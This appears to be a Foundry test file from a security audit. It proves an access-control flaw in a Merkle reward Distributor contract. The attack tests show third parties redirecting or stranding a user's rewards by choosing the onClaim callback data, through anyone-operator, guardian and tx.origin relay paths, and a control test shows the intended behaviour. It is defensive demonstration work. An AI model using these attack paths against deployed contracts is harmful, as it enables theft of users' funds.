// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.17;

import { Test } from "forge-std/Test.sol";
import { console } from "forge-std/console.sol";

import { Distributor, MerkleTree } from "../../contracts/Distributor.sol";
import { Fixture } from "../Fixture.t.sol";
import { IAccessControlManager } from "../../contracts/interfaces/IAccessControlManager.sol";
import { IClaimRecipient } from "../../contracts/interfaces/IClaimRecipient.sol";
import { IERC20 } from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

/// @notice An HONEST, correctly-implemented claim-recipient contract of the kind the
///         `IClaimRecipient`/`onClaim` hook exists for. The README describes recipients
///         that act on the claim data (compounders/swappers/vault adapters). This one
///         forwards the rewards it receives to a destination carried in `data` (a faithful
///         stand-in for "swap this token and send the output to X" / a strategy selector).
///         When `data` is empty it instead records an internal credit for `user` so the
///         rewards remain attributed to the user.
///
/// @dev    The contract is NOT malicious and NOT misconfigured: it does exactly what the
///         hook is designed for. onClaim does not receive msg.sender, so it cannot tell a
///         legitimate user-driven claim apart from a third party's claim.
contract HonestForwardingRecipient is IClaimRecipient {
    bytes32 public constant CALLBACK_SUCCESS = keccak256("IClaimRecipient.onClaim");

    // internal credit the recipient keeps for a user when no routing data is supplied
    mapping(address => mapping(address => uint256)) public creditedTo; // user => token => amount

    function onClaim(
        address user,
        address token,
        uint256 /* amount */,
        bytes memory data
    ) external returns (bytes32) {
        uint256 bal = IERC20(token).balanceOf(address(this));
        if (data.length != 0) {
            // "Route the proceeds as the claim data instructs" (e.g. swap output destination).
            address destination = abi.decode(data, (address));
            IERC20(token).transfer(destination, bal);
        } else {
            // No routing data: keep the tokens attributed to the user internally.
            creditedTo[user][token] += bal;
        }
        return CALLBACK_SUCCESS;
    }
}

/// @notice A contract the user interacts with for some unrelated reason, in the same tx
///         (exercises the tx.origin == user authorisation path). It relays a claim the
///         attacker pre-loaded, with attacker-chosen data, for the calling user.
contract UserCalledHelper {
    Distributor public immutable distributor;

    constructor(Distributor _distributor) {
        distributor = _distributor;
    }

    function doSomethingThenRelay(
        address user,
        address token,
        uint256 amount,
        bytes32[] calldata proof,
        bytes calldata attackerData
    ) external {
        address[] memory users = new address[](1);
        address[] memory tokens = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        bytes32[][] memory proofs = new bytes32[][](1);
        address[] memory recipients = new address[](1);
        bytes[] memory datas = new bytes[](1);
        users[0] = user;
        tokens[0] = token;
        amounts[0] = amount;
        proofs[0] = proof;
        recipients[0] = address(0); // cannot override recipient as non-user; uses the user's default
        datas[0] = attackerData; // but CAN choose the callback data
        distributor.claimWithRecipient(users, tokens, amounts, proofs, recipients, datas);
    }
}

/// @title ACL-H1: a third party chooses the onClaim `data` sent to the user's own default recipient
/// @notice Proves that a party other than the user (an operator enabled via
///         `operators[user][address(0)]`, the guardian, or any contract the user calls via the
///         tx.origin path) can call `claimWithRecipient` for the user with attacker-chosen `data`,
///         and the user's rewards are routed to a destination the user never chose - even though
///         the user configured an honest, correct recipient. Control: the user's own claim with the
///         user's own data routes the rewards where the user intended.
contract ACL_H1_Test is Fixture {
    Distributor public distributor;
    Distributor public distributorImpl;

    HonestForwardingRecipient public recipient;

    address internal victim; // the honest user
    address internal attacker; // a party other than the user
    address internal victimVault; // where the victim intends their rewards to go
    address internal attackerSink; // where the attacker redirects the rewards

    uint256 internal constant REWARD = 100e18;

    function setUp() public override {
        super.setUp();

        distributorImpl = new Distributor();
        distributor = Distributor(deployUUPS(address(distributorImpl), hex""));
        distributor.initialize(IAccessControlManager(address(accessControlManager)));

        victim = alice;
        attacker = charlie;
        victimVault = address(uint160(uint256(keccak256("victimVault"))));
        attackerSink = address(uint160(uint256(keccak256("attackerSink"))));
        vm.label(victimVault, "VictimVault");
        vm.label(attackerSink, "AttackerSink");

        // The victim deploys/uses an honest recipient and sets it as their DEFAULT recipient (token 0).
        recipient = new HonestForwardingRecipient();
        vm.prank(victim);
        distributor.setClaimRecipient(address(recipient), address(0));

        // Fund the Distributor with the pooled campaign rewards.
        angle.mint(address(distributor), REWARD);
    }

    /*//////////////////////////////////////////////////////////////////////////
                                 MERKLE HELPERS
    //////////////////////////////////////////////////////////////////////////*/

    function _leaf(address user, address token, uint256 amount) internal pure returns (bytes32) {
        return keccak256(abi.encode(user, token, amount));
    }

    function _hashPair(bytes32 a, bytes32 b) internal pure returns (bytes32) {
        return a < b ? keccak256(abi.encode(a, b)) : keccak256(abi.encode(b, a));
    }

    /// @dev Builds a 2-leaf tree (victim leaf + a filler leaf) and publishes the root as governor.
    ///      Returns the victim's proof (the sibling leaf).
    function _publishTreeForVictim(uint256 amount) internal returns (bytes32[] memory proof) {
        bytes32 victimLeaf = _leaf(victim, address(angle), amount);
        bytes32 fillerLeaf = _leaf(bob, address(angle), 1e18); // unrelated sibling
        bytes32 root = _hashPair(victimLeaf, fillerLeaf);

        vm.prank(governor);
        distributor.updateTree(MerkleTree({ merkleRoot: root, ipfsHash: keccak256("IPFS_HASH") }));
        vm.warp(distributor.endOfDisputePeriod() + 1); // make the root effective

        proof = new bytes32[](1);
        proof[0] = fillerLeaf;

        // sanity: proof must be valid for the victim leaf
        assertEq(_hashPair(victimLeaf, proof[0]), distributor.getMerkleRoot(), "tree setup invalid");
    }

    function _claimArgs(uint256 amount, bytes32[] memory proof, bytes memory data)
        internal
        view
        returns (
            address[] memory users,
            address[] memory tokens,
            uint256[] memory amounts,
            bytes32[][] memory proofs,
            address[] memory recipients,
            bytes[] memory datas
        )
    {
        users = new address[](1);
        tokens = new address[](1);
        amounts = new uint256[](1);
        proofs = new bytes32[][](1);
        recipients = new address[](1);
        datas = new bytes[](1);
        users[0] = victim;
        tokens[0] = address(angle);
        amounts[0] = amount;
        proofs[0] = proof;
        recipients[0] = address(0); // force the user's default recipient to be used
        datas[0] = data;
    }

    /*//////////////////////////////////////////////////////////////////////////
                                  CONTROL CASE
    //////////////////////////////////////////////////////////////////////////*/

    /// @notice The victim claims for themselves with their OWN routing data: rewards go to the
    ///         destination the victim chose. This is the intended behaviour.
    function test_Control_UserClaimsWithOwnData() public {
        bytes32[] memory proof = _publishTreeForVictim(REWARD);
        bytes memory victimData = abi.encode(victimVault);

        (
            address[] memory users,
            address[] memory tokens,
            uint256[] memory amounts,
            bytes32[][] memory proofs,
            address[] memory recipients,
            bytes[] memory datas
        ) = _claimArgs(REWARD, proof, victimData);

        vm.prank(victim);
        distributor.claimWithRecipient(users, tokens, amounts, proofs, recipients, datas);

        assertEq(angle.balanceOf(victimVault), REWARD, "victim's chosen vault should receive rewards");
        assertEq(angle.balanceOf(attackerSink), 0, "attacker sink must be empty in control");
        assertEq(angle.balanceOf(address(recipient)), 0, "recipient forwarded everything");
    }

    /*//////////////////////////////////////////////////////////////////////////
                           ATTACK: operators[user][address(0)] == 1
    //////////////////////////////////////////////////////////////////////////*/

    /// @notice The victim enabled "anyone can claim for me" (operators[victim][0] = 1), a documented
    ///         keeper/convenience setting. An unrelated attacker claims for the victim and supplies
    ///         data that routes the victim's rewards to the attacker's sink.
    function test_Attack_AnyoneOperator_RedirectsRewards() public {
        bytes32[] memory proof = _publishTreeForVictim(REWARD);

        // victim enables anyone-can-claim (operator == address(0))
        vm.prank(victim);
        distributor.toggleOperator(victim, address(0));
        assertEq(distributor.operators(victim, address(0)), 1);

        bytes memory attackerData = abi.encode(attackerSink);
        (
            address[] memory users,
            address[] memory tokens,
            uint256[] memory amounts,
            bytes32[][] memory proofs,
            address[] memory recipients,
            bytes[] memory datas
        ) = _claimArgs(REWARD, proof, attackerData);

        // attacker (not the victim, not a trusted role) triggers the claim
        vm.prank(attacker);
        distributor.claimWithRecipient(users, tokens, amounts, proofs, recipients, datas);

        // IMPACT: the victim's rewards ended up where the victim did NOT choose.
        assertEq(angle.balanceOf(attackerSink), REWARD, "attacker redirected the victim's rewards");
        assertEq(angle.balanceOf(victimVault), 0, "victim's intended destination got nothing");
        (uint208 claimedAmt, , ) = distributor.claimed(victim, address(angle));
        assertEq(claimedAmt, REWARD, "claim is consumed for the victim");
    }

    /*//////////////////////////////////////////////////////////////////////////
                           ATTACK: guardian path (INV-14)
    //////////////////////////////////////////////////////////////////////////*/

    /// @notice The guardian (semi-trusted, "must not reallocate user funds") claims for the victim
    ///         with chosen data, redirecting the victim's rewards. Breaks the Guardian-Restriction
    ///         invariant: no user opt-in is required.
    function test_Attack_Guardian_RedirectsRewards() public {
        bytes32[] memory proof = _publishTreeForVictim(REWARD);

        bytes memory attackerData = abi.encode(attackerSink);
        (
            address[] memory users,
            address[] memory tokens,
            uint256[] memory amounts,
            bytes32[][] memory proofs,
            address[] memory recipients,
            bytes[] memory datas
        ) = _claimArgs(REWARD, proof, attackerData);

        vm.prank(guardian);
        distributor.claimWithRecipient(users, tokens, amounts, proofs, recipients, datas);

        assertEq(angle.balanceOf(attackerSink), REWARD, "guardian redirected the victim's rewards");
        assertEq(angle.balanceOf(victimVault), 0, "victim's intended destination got nothing");
    }

    /*//////////////////////////////////////////////////////////////////////////
                           ATTACK: tx.origin == user path
    //////////////////////////////////////////////////////////////////////////*/

    /// @notice The victim never enabled any operator. They simply call some unrelated attacker
    ///         contract in a transaction. Because `_claim` authorises `tx.origin == user`, that
    ///         contract can claim for the victim with attacker-chosen data.
    function test_Attack_TxOriginRelay_RedirectsRewards() public {
        bytes32[] memory proof = _publishTreeForVictim(REWARD);

        // No operator is set for the victim.
        assertEq(distributor.operators(victim, address(0)), 0);

        UserCalledHelper helper = new UserCalledHelper(distributor);
        bytes memory attackerData = abi.encode(attackerSink);

        // victim is the EOA initiating the tx (tx.origin), calling the attacker's contract
        vm.prank(victim, victim); // msg.sender = tx.origin = victim
        helper.doSomethingThenRelay(victim, address(angle), REWARD, proof, attackerData);

        assertEq(angle.balanceOf(attackerSink), REWARD, "tx.origin path redirected the victim's rewards");
        assertEq(angle.balanceOf(victimVault), 0, "victim's intended destination got nothing");
    }

    /*//////////////////////////////////////////////////////////////////////////
                         ATTACK: empty data strands the rewards
    //////////////////////////////////////////////////////////////////////////*/

    /// @notice A third party can also pass EMPTY data, so the onClaim hook never runs with any
    ///         routing instruction. Here the honest recipient keeps the tokens internally but they
    ///         are credited to `user` only if onClaim runs; with empty data the callback is skipped
    ///         entirely (data.length == 0 in _claim), so the tokens sit in the recipient with no
    ///         onClaim attribution at all. The claim is consumed, so the user cannot re-trigger it.
    function test_Attack_EmptyData_SkipsCallbackAndStrandsRewards() public {
        bytes32[] memory proof = _publishTreeForVictim(REWARD);

        vm.prank(victim);
        distributor.toggleOperator(victim, address(0));

        (
            address[] memory users,
            address[] memory tokens,
            uint256[] memory amounts,
            bytes32[][] memory proofs,
            address[] memory recipients,
            bytes[] memory datas
        ) = _claimArgs(REWARD, proof, bytes("")); // empty data

        vm.prank(attacker);
        distributor.claimWithRecipient(users, tokens, amounts, proofs, recipients, datas);

        // Tokens sit in the recipient contract, the onClaim callback never ran (no internal credit),
        // yet the victim's claim is consumed so they cannot claim again.
        assertEq(angle.balanceOf(address(recipient)), REWARD, "tokens stranded in recipient");
        assertEq(recipient.creditedTo(victim, address(angle)), 0, "onClaim was skipped: no attribution");
        (uint208 claimedAmt2, , ) = distributor.claimed(victim, address(angle));
        assertEq(claimedAmt2, REWARD, "claim consumed; victim cannot re-claim");
    }
}
